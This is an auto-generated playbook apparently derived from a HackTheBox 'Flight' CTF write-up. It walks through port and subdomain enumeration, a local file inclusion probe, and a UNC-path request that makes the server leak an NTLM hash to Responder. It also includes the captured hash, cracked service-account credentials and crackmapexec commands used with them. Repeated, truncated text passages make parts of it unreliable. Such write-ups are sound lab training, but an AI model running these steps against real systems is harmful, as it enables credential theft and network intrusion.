# Enumeration

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-743B5036C955E72E`
> Repository: Adamkadaban/CTFs
> Original path: 3.Boxes/HackTheBox/Flight/README.md
> Source: https://github.com/Adamkadaban/CTFs/blob/ea683463e77d8867fb31dae4cb4fa6dd3da68852/3.Boxes/HackTheBox/Flight/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `lfi`
**Platform:** CTFs
**Difficulty:** 

## Description

nmap -sC -sV {target_ip} One thing to note is we also have DNS on this machine.

## Concept

nmap -sC -sV {target_ip} One thing to note is we also have DNS on this machine.

## Objective

Reproduce the documented solution for Enumeration and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- nmap
- whatweb
- gobuster
- dnsmap & fierce

## Tools

nmap, gobuster, netcat, file, hashcat, openssl, smbclient, responder, nslookup

## Phases

### analysis: nmap

nmap -sC -sV {target_ip} One thing to note is we also have DNS on this machine.

**Expected:** Starting Nmap 7.93 ( https://nmap.org ) at 2023-02-24 09:16 EST
Nmap scan report for {target_ip}
Host is up (0.046s latency).
Not shown: 988 filtered tcp ports (no-response)
PORT     STATE SERVICE       VERSION
53/tcp   open  domain        Simple DNS Plus
80/tcp   open  http          Apache httpd 2.4.52 ((Win64) OpenSSL/1.1.1m PHP/8.1.1)
|_http-server-header: Apache/2.4.52 (Win64) OpenSSL/1.1.1m PHP/8.1.1
|_http-title: g0 Aviation
| http-methods: 
|_  Potentially risky methods: TRACE
88/tcp   open  kerberos-sec  Microsoft Windows Kerberos (server time: 2023-02-24 21:16:43Z)
135/tcp  open  msrpc         Microsoft Windows RPC
139/tcp  open  netbios-ssn   Microsoft Windows netbios-ssn
389/tcp  open  ldap          Microsoft Windows Active Directory LDAP (Domain: flight.htb0., Site: Default-First-Site-Name)
445/tcp  open  microsoft-ds?
464/tcp  open  kpasswd5?
593/tcp  open  ncacn_http    Microsoft Windows RPC over HTTP 1.0
636/tcp  open  tcpwrapped
3268/tcp open  ldap          Microsoft W

### analysis: whatweb

whatweb flight.htb All of these versions look fine at first glance.

**Expected:** http://flight.htb [200 OK] Apache[2.4.52], Country[RESERVED][ZZ], HTML5, HTTPServer[Apache/2.4.52 (Win64) OpenSSL/1.1.1m PHP/8.1.1], IP[{target_ip}], JQuery[1.4.2], OpenSSL[1.1.1m], PHP[8.1.1], Script[text/javascript], Title[g0 Aviation]

### analysis: gobuster

gobuster dir -u {target_ip} -w /usr/share/wordlists/dirbuster/directory-list-2.3-medium.txt

**Expected:** ===============================================================
Gobuster v3.3
by OJ Reeves (@TheColonial) & Christian Mehlmauer (@firefart)
===============================================================
[+] Url:                     http://{target_ip}
[+] Method:                  GET
[+] Threads:                 50
[+] Wordlist:                /usr/share/wordlists/dirbuster/directory-list-2.3-medium.txt
[+] Negative Status codes:   404
[+] User Agent:              gobuster/3.3
[+] Timeout:                 10s
===============================================================
2023/02/24 09:22:12 Starting gobuster in directory enumeration mode
===============================================================
/images               (Status: 301) [Size: 337] [--> http://{target_ip}/images/]
/Images               (Status: 301) [Size: 337] [--> http://{target_ip}/Images/]
/css                  (Status: 301) [Size: 334] [--> http://{target_ip}/css/]
/js                   (Status: 301) [Size: 33

### exploitation: dnsmap & fierce

Since we have DNS open, I thought to bruteforce subdomains: dnsmap flight.htb This wasn't able to find anything with the default wordlist fierce --wide --dns-servers {target_ip} --domain flight.htb We can use nslookup to confirm that something exists: nslookup

Documented artifact:
NS: g0.flight.htb.
SOA: g0.flight.htb. ({target_ip})
Zone: failure
Wildcard: failure

### exploitation: dnsmap & fierce (command 2)

Since we have DNS open, I thought to bruteforce subdomains: dnsmap flight.htb This wasn't able to find anything with the default wordlist fierce --wide --dns-servers {target_ip} --domain flight.htb We can use nslookup to confirm that something exists: nslookup

Documented artifact:
> server {target_ip}
Default server: {target_ip}
Address: {target_ip}#53
> g0.flight.htb
;; communications error to {target_ip}#53: timed out
Server:		{target_ip}
Address:	{target_ip}#53

Name:	g0.flight.htb
Address: {target_ip}
Name:	g0.flight.htb
Address: dead:beef::6439:b344:584e:ecb5
Name:	g0.flight.htb
Address: dead:beef::13d
> flight.htb
;; communications error to {target_ip}#53: timed out
Server:		{target_ip}
Address:	{target_ip}#53

Name:	flight.htb
Address: {target_ip}
>

### analysis: gobuster vhost

gobuster vhost -u flight.htb -w /usr/share/wordlists/seclists/Discovery/DNS/bitquark-subdomains-top100000.txt --append-domain

**Expected:** ===============================================================
Gobuster v3.3
by OJ Reeves (@TheColonial) & Christian Mehlmauer (@firefart)
===============================================================
[+] Url:             http://flight.htb
[+] Method:          GET
[+] Threads:         10
[+] Wordlist:        /usr/share/wordlists/seclists/Discovery/DNS/bitquark-subdomains-top100000.txt
[+] User Agent:      gobuster/3.3
[+] Timeout:         10s
[+] Append Domain:   true
===============================================================
2023/02/24 09:44:56 Starting gobuster in VHOST enumeration mode
===============================================================
Found: school.flight.htb Status: 200 [Size: 3996]
Found: *.flight.htb Status: 400 [Size: 326]
===============================================================
2023/02/24 09:53:22 Finished
===============================================================

### analysis: LFI

One thing that is interesting is that the website seems to be a php page but renders html pages using a view parameter: I thought there might be some local file inclusion through directory traversal, but inputting "..\" or any other variation always got me a "Suspicious Activity Blocked!" response. I also tried fuzzing the input and found out that they are blocking anything with the following in it: Unfortunately nothing really worked there. Luckily, I eventually realized that we can view the so

Documented artifact:
http://school.flight.htb/index.php?view=blogfilter

### analysis: LFI (command 2)

One thing that is interesting is that the website seems to be a php page but renders html pages using a view parameter: I thought there might be some local file inclusion through directory traversal, but inputting "..\" or any other variation always got me a "Suspicious Activity Blocked!" response. I also tried fuzzing the input and found out that they are blocking anything with the following in it: Unfortunately nothing really worked there. Luckily, I eventually realized that we can view the so

Documented artifact:
..
\
filter
htaccess

### analysis: LFI (command 3)

One thing that is interesting is that the website seems to be a php page but renders html pages using a view parameter: I thought there might be some local file inclusion through directory traversal, but inputting "..\" or any other variation always got me a "Suspicious Activity Blocked!" response. I also tried fuzzing the input and found out that they are blocking anything with the following in it: Unfortunately nothing really worked there. Luckily, I eventually realized that we can view the so

Documented artifact:
http://school.flight.htb/index.php?view=index.php

### analysis: Responder

Since this is a windows machine and our website is accessing windows files, we can try to make it access a share. If LLMNR is enabled, we can use Responder to capture the hash of the machine when we try to make it make a request to a fake share. We can run responder with sudo Responder.py -I tun0 and then make it request a random share: We then receive an NTLM hash in responder: We can crack this hash using hashcat hash /usr/share/wordlists/rockyou.txt We get the following credentials: SVC_APACH

Documented artifact:
http://school.flight.htb/index.php?view=///fakeShare/fakeFile

**Expected:** svc_apache::flight:d6e67fda3151bcec:EB7E5585363A7439240984EDB0603F76:0101000000000000809416D35648D901A409A0D734CDFD020000000002000800460053004500330001001E00570049004E002D005800560049004F004B0038003500480054005A00490004003400570049004E002D005800560049004F004B0038003500480054005A0049002E0046005300450033002E004C004F00430041004C000300140046005300450033002E004C004F00430041004C000500140046005300450033002E004C004F00430041004C0007000800809416D35648D901060004000200000008003000300000000000000000000000003000000837682DDB8BCAA9C61AC7A832FE85586E386A5CC53B209CAF42E16F71C8DDAB0A001000000000000000000000000000000000000900200063006900660073002F00310030002E00310030002E00310034002E00340038000000000000000000

### analysis: CME

Now that we have credentials, we can try to use them to log in cme smb {target_ip} 'svc_apache' -p 'S@Ss!K@*t13' This doesn't seem to get us anywhere (we also cannot log in through winrm) However, we can do some enumeration: cme smb {target_ip} -u 'svc_apache' -p 'S@Ss!K@*t13' --groups --local-groups --loggedon-users --rid-brute --sessions --users --shares --pass-pol Based on this, we can see a list of shares that we can read and a list of other users I tried enumerating the smb shares for sen

Documented artifact:
SMB         {target_ip}    445    G0               [*] Windows 10.0 Build 17763 x64 (name:G0) (domain:flight.htb) (signing:True) (SMBv1:False)
SMB         {target_ip}    445    G0               [+] flight.htb\svc_apache:S@Ss!K@*t13 
SMB         {target_ip}    445    G0               [+] Enumerated shares
SMB         {target_ip}    445    G0               Share           Permissions     Remark
SMB         {target_ip}    445    G0               -----           -----------     ------
SMB         {target_ip}    445    G0               ADMIN$                          Remote Admin
SMB         {target_ip}    445    G0               C$                              Default share
SMB         {target_ip}    445    G0               IPC$            READ            Remote IPC
SMB         {target_ip}    445    G0               NETLOGON        READ            Logon server share 
SMB         {target_ip}    445    G0               Shared          READ            
SMB         {target

### analysis: CME (command 2)

Now that we have credentials, we can try to use them to log in cme smb {target_ip} 'svc_apache' -p 'S@Ss!K@*t13' This doesn't seem to get us anywhere (we also cannot log in through winrm) However, we can do some enumeration: cme smb {target_ip} -u 'svc_apache' -p 'S@Ss!K@*t13' --groups --local-groups --loggedon-users --rid-brute --sessions --users --shares --pass-pol Based on this, we can see a list of shares that we can read and a list of other users I tried enumerating the smb shares for sen

Documented artifact:
flight.htb\Administrator  
flight.htb\Guest          
flight.htb\krbtgt         
flight.htb\S.Moon         
flight.htb\R.Cold         
flight.htb\G.Lors         
flight.htb\L.Kein         
flight.htb\M.Gold         
flight.htb\C.Bum          
flight.htb\W.Walker       
flight.htb\I.Francis      
flight.htb\D.Truff        
flight.htb\V.Stevens      
flight.htb\svc_apache     
flight.htb\O.Possum

## Source

- Repository: `Adamkadaban/CTFs`
- Path: `3.Boxes/HackTheBox/Flight/README.md`
- Commit: `ea683463e77d8867fb31dae4cb4fa6dd3da68852`
- URL: https://github.com/Adamkadaban/CTFs/blob/ea683463e77d8867fb31dae4cb4fa6dd3da68852/3.Boxes/HackTheBox/Flight/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
